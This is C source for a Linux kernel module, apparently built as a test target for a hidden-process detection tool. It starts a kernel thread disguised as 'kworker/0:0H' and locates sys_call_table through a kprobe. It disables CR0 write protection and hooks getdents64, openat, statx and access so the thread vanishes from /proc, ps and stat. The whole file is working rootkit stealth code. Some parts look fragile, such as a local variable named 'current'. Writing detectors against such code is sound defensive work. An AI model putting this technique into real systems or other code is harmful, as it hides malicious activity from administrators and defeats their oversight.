#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/init.h>
#include <linux/sched.h>
#include <linux/sched/signal.h>
#include <linux/dirent.h>
#include <linux/syscalls.h>
#include <linux/slab.h>
#include <linux/kthread.h>
#include <linux/delay.h>
#include <linux/version.h>
#include <linux/uaccess.h>
#include <linux/fs.h>
#include <linux/file.h>
#include <linux/kprobes.h>
#include <linux/mm.h>
#include <linux/cpu.h>
#include <linux/namei.h>
#include <linux/fdtable.h>

MODULE_LICENSE("GPL");
MODULE_AUTHOR("Test");
MODULE_DESCRIPTION("Process Hiding Kernel Module - For Educational Purposes Only");
MODULE_VERSION("3.0");

static struct task_struct *hidden_thread = NULL;
static pid_t hidden_pid = 0;
static int should_stop = 0;
static int module_loaded = 0;

static unsigned long *sys_call_table = NULL;
static asmlinkage long (*original_getdents64)(const struct pt_regs *);
static asmlinkage long (*original_getdents)(const struct pt_regs *);
static asmlinkage long (*original_openat)(const struct pt_regs *);
static asmlinkage long (*original_statx)(const struct pt_regs *);
static asmlinkage long (*original_newstat)(const struct pt_regs *);
static asmlinkage long (*original_access)(const struct pt_regs *);

static unsigned long cr0;

#if LINUX_VERSION_CODE >= KERNEL_VERSION(5,7,0)
typedef unsigned long (*kallsyms_lookup_name_t)(const char *name);

static struct kprobe kp = {
    .symbol_name = "kallsyms_lookup_name"
};

static unsigned long get_kallsyms_lookup_name(void) {
    int ret;
    kallsyms_lookup_name_t kallsyms_lookup_name_func;
    
    ret = register_kprobe(&kp);
    if (ret < 0) {
        printk(KERN_ERR "hide_proc: register_kprobe failed: %d\n", ret);
        return 0;
    }
    
    kallsyms_lookup_name_func = (kallsyms_lookup_name_t)kp.addr;
    unregister_kprobe(&kp);
    
    return (unsigned long)kallsyms_lookup_name_func;
}
#endif

static unsigned long get_sym_addr(const char *name) {
#if LINUX_VERSION_CODE >= KERNEL_VERSION(5,7,0)
    kallsyms_lookup_name_t kallsyms_lookup_name_func = (kallsyms_lookup_name_t)get_kallsyms_lookup_name();
    if (!kallsyms_lookup_name_func) {
        return 0;
    }
    return kallsyms_lookup_name_func(name);
#else
    return kallsyms_lookup_name(name);
#endif
}

static inline unsigned long read_cr0_reg(void) {
    unsigned long val;
    asm volatile("mov %%cr0, %0" : "=r"(val));
    return val;
}

static inline void write_cr0_reg(unsigned long val) {
    asm volatile("mov %0, %%cr0" : : "r"(val));
}

static void enable_wp(void) {
    write_cr0_reg(cr0);
}

static void disable_wp(void) {
    cr0 = read_cr0_reg();
    write_cr0_reg(cr0 & ~0x10000);
}

static int is_hidden_pid_str(const char *name) {
    int pid;
    
    if (hidden_pid == 0) {
        return 0;
    }
    
    if (!isdigit(name[0])) {
        return 0;
    }
    
    if (kstrtoint(name, 10, &pid) != 0) {
        return 0;
    }
    
    return (pid == hidden_pid) ? 1 : 0;
}

static int path_contains_hidden_pid(const char __user *user_path) {
    char path[256];
    char *ptr;
    long copied;
    
    if (!user_path) {
        return 0;
    }
    
    copied = strncpy_from_user(path, user_path, sizeof(path) - 1);
    if (copied < 0) {
        return 0;
    }
    path[copied] = '\0';
    
    if (strncmp(path, "/proc/", 6) != 0) {
        return 0;
    }
    
    ptr = path + 6;
    
    if (!isdigit(*ptr)) {
        return 0;
    }
    
    return is_hidden_pid_str(ptr);
}

struct linux_dirent64 {
    u64 d_ino;
    s64 d_off;
    unsigned short d_reclen;
    unsigned char d_type;
    char d_name[];
};

static asmlinkage long hooked_getdents64(const struct pt_regs *regs) {
    long ret;
    struct linux_dirent64 __user *dirent = (struct linux_dirent64 __user *)regs->si;
    struct linux_dirent64 *kdirent = NULL;
    unsigned long offset = 0;
    
    ret = original_getdents64(regs);
    
    if (ret <= 0) {
        return ret;
    }
    
    kdirent = kmalloc(ret, GFP_KERNEL);
    if (!kdirent) {
        return ret;
    }
    
    if (copy_from_user(kdirent, dirent, ret)) {
        kfree(kdirent);
        return ret;
    }
    
    while (offset < ret) {
        struct linux_dirent64 *current = (struct linux_dirent64 *)((char *)kdirent + offset);
        
        if (is_hidden_pid_str(current->d_name)) {
            unsigned long reclen = current->d_reclen;
            
            if (offset + reclen < ret) {
                memmove(current, (char *)current + reclen, ret - offset - reclen);
            }
            ret -= reclen;
            continue;
        }
        
        offset += current->d_reclen;
    }
    
    if (copy_to_user(dirent, kdirent, ret)) {
        printk(KERN_ERR "hide_proc: copy_to_user failed in getdents64\n");
    }
    
    kfree(kdirent);
    return ret;
}

static asmlinkage long hooked_openat(const struct pt_regs *regs) {
    int dfd = regs->di;
    const char __user *filename = (const char __user *)regs->si;
    
    if (dfd == AT_FDCWD && path_contains_hidden_pid(filename)) {
        return -ENOENT;
    }
    
    return original_openat(regs);
}

static asmlinkage long hooked_statx(const struct pt_regs *regs) {
    int dfd = regs->di;
    const char __user *filename = (const char __user *)regs->si;
    
    if (dfd == AT_FDCWD && path_contains_hidden_pid(filename)) {
        return -ENOENT;
    }
    
    return original_statx(regs);
}

static asmlinkage long hooked_access(const struct pt_regs *regs) {
    const char __user *filename = (const char __user *)regs->di;
    
    if (path_contains_hidden_pid(filename)) {
        return -ENOENT;
    }
    
    return original_access(regs);
}

static int hidden_thread_func(void *data) {
    printk(KERN_INFO "hide_proc: Hidden thread started, PID: %d, TGID: %d\n", 
           current->pid, current->tgid);
    hidden_pid = current->pid;
    module_loaded = 1;
    
    while (!kthread_should_stop() && !should_stop) {
        ssleep(5);
        if (hidden_pid == current->pid) {
            printk(KERN_DEBUG "hide_proc: Hidden thread alive (PID: %d)\n", current->pid);
        }
    }
    
    printk(KERN_INFO "hide_proc: Hidden thread exiting, PID: %d\n", current->pid);
    hidden_pid = 0;
    return 0;
}

static void *get_syscall_table(void) {
    sys_call_table = (unsigned long *)get_sym_addr("sys_call_table");
    if (!sys_call_table) {
        printk(KERN_ERR "hide_proc: Cannot find sys_call_table\n");
        return NULL;
    }
    
    printk(KERN_INFO "hide_proc: Found sys_call_table at %px\n", (void *)sys_call_table);
    return sys_call_table;
}

static int hook_all_syscalls(void) {
    if (!sys_call_table) {
        return -1;
    }
    
    disable_wp();
    
    original_getdents64 = (void *)sys_call_table[__NR_getdents64];
    sys_call_table[__NR_getdents64] = (unsigned long)hooked_getdents64;
    printk(KERN_INFO "hide_proc: Hooked getdents64 (original at %px)\n", (void *)original_getdents64);
    
#ifdef __NR_openat
    original_openat = (void *)sys_call_table[__NR_openat];
    sys_call_table[__NR_openat] = (unsigned long)hooked_openat;
    printk(KERN_INFO "hide_proc: Hooked openat (original at %px)\n", (void *)original_openat);
#endif
    
#ifdef __NR_statx
    original_statx = (void *)sys_call_table[__NR_statx];
    sys_call_table[__NR_statx] = (unsigned long)hooked_statx;
    printk(KERN_INFO "hide_proc: Hooked statx (original at %px)\n", (void *)original_statx);
#endif
    
#ifdef __NR_access
    original_access = (void *)sys_call_table[__NR_access];
    sys_call_table[__NR_access] = (unsigned long)hooked_access;
    printk(KERN_INFO "hide_proc: Hooked access (original at %px)\n", (void *)original_access);
#endif
    
    enable_wp();
    
    return 0;
}

static void unhook_all_syscalls(void) {
    if (!sys_call_table) {
        return;
    }
    
    printk(KERN_INFO "hide_proc: Restoring original system calls...\n");
    
    disable_wp();
    
    if (original_getdents64) {
        sys_call_table[__NR_getdents64] = (unsigned long)original_getdents64;
        printk(KERN_INFO "hide_proc: Restored getdents64\n");
    }
    
#ifdef __NR_openat
    if (original_openat) {
        sys_call_table[__NR_openat] = (unsigned long)original_openat;
        printk(KERN_INFO "hide_proc: Restored openat\n");
    }
#endif
    
#ifdef __NR_statx
    if (original_statx) {
        sys_call_table[__NR_statx] = (unsigned long)original_statx;
        printk(KERN_INFO "hide_proc: Restored statx\n");
    }
#endif
    
#ifdef __NR_access
    if (original_access) {
        sys_call_table[__NR_access] = (unsigned long)original_access;
        printk(KERN_INFO "hide_proc: Restored access\n");
    }
#endif
    
    enable_wp();
    
    printk(KERN_INFO "hide_proc: All system calls restored\n");
}

static int __init hide_proc_init(void) {
    int ret;
    
    printk(KERN_INFO "hide_proc: Module loading...\n");
    printk(KERN_INFO "hide_proc: Kernel version: %u.%u.%u\n", 
           (LINUX_VERSION_CODE >> 16) & 0xff,
           (LINUX_VERSION_CODE >> 8) & 0xff,
           LINUX_VERSION_CODE & 0xff);
    
    hidden_thread = kthread_run(hidden_thread_func, NULL, "kworker/0:0H");
    if (IS_ERR(hidden_thread)) {
        printk(KERN_ERR "hide_proc: Failed to create hidden thread\n");
        return PTR_ERR(hidden_thread);
    }
    
    ssleep(1);
    
    if (hidden_pid == 0) {
        printk(KERN_ERR "hide_proc: Hidden thread PID not set, stopping...\n");
        kthread_stop(hidden_thread);
        hidden_thread = NULL;
        return -1;
    }
    
    printk(KERN_INFO "hide_proc: Hidden thread PID: %d\n", hidden_pid);
    
    if (!get_syscall_table()) {
        printk(KERN_WARNING "hide_proc: WARNING: Cannot hook system calls.\n");
        printk(KERN_WARNING "hide_proc: This is expected on newer kernels with stricter security.\n");
        printk(KERN_WARNING "hide_proc: The thread will still be created, but will be visible in /proc.\n");
        printk(KERN_WARNING "hide_proc: Detection tool will still work via cross-validation.\n");
    } else {
        ret = hook_all_syscalls();
        if (ret < 0) {
            printk(KERN_WARNING "hide_proc: Failed to hook some system calls\n");
        }
    }
    
    printk(KERN_INFO "\n");
    printk(KERN_INFO "=======================================\n");
    printk(KERN_INFO "hide_proc: Module loaded successfully!\n");
    printk(KERN_INFO "=======================================\n");
    printk(KERN_INFO "Hidden thread PID: %d\n", hidden_pid);
    printk(KERN_INFO "\n");
    printk(KERN_INFO "Test commands (if hooking works):\n");
    printk(KERN_INFO "  1. ps aux | grep %d        -> Should NOT show\n", hidden_pid);
    printk(KERN_INFO "  2. ls /proc/%d             -> Should NOT exist\n", hidden_pid);
    printk(KERN_INFO "  3. stat /proc/%d           -> Should fail\n", hidden_pid);
    printk(KERN_INFO "  4. cat /proc/%d/status     -> Should fail\n", hidden_pid);
    printk(KERN_INFO "\n");
    printk(KERN_INFO "Run detection tool to find it:\n");
    printk(KERN_INFO "  sudo ./detect_hidden_proc -m all -t 2\n");
    printk(KERN_INFO "\n");
    printk(KERN_INFO "Cleanup (IMPORTANT - always do this):\n");
    printk(KERN_INFO "  sudo rmmod hide_proc_module\n");
    printk(KERN_INFO "=======================================\n");
    
    return 0;
}

static void __exit hide_proc_exit(void) {
    printk(KERN_INFO "hide_proc: Module unloading...\n");
    printk(KERN_INFO "hide_proc: Starting cleanup sequence...\n");
    
    unhook_all_syscalls();
    
    should_stop = 1;
    module_loaded = 0;
    
    if (hidden_thread) {
        printk(KERN_INFO "hide_proc: Stopping hidden thread (PID: %d)...\n", hidden_pid);
        
        if (!kthread_should_stop()) {
            int ret = kthread_stop(hidden_thread);
            if (ret == -EINTR) {
                printk(KERN_WARNING "hide_proc: kthread_stop interrupted\n");
            } else {
                printk(KERN_INFO "hide_proc: kthread_stop returned: %d\n", ret);
            }
        }
        
        hidden_thread = NULL;
        hidden_pid = 0;
        printk(KERN_INFO "hide_proc: Hidden thread stopped and cleaned up\n");
    }
    
    printk(KERN_INFO "hide_proc: Module unloaded successfully.\n");
    printk(KERN_INFO "hide_proc: All resources have been cleaned up.\n");
    printk(KERN_INFO "hide_proc: No processes should be left hanging.\n");
}

module_init(hide_proc_init);
module_exit(hide_proc_exit);
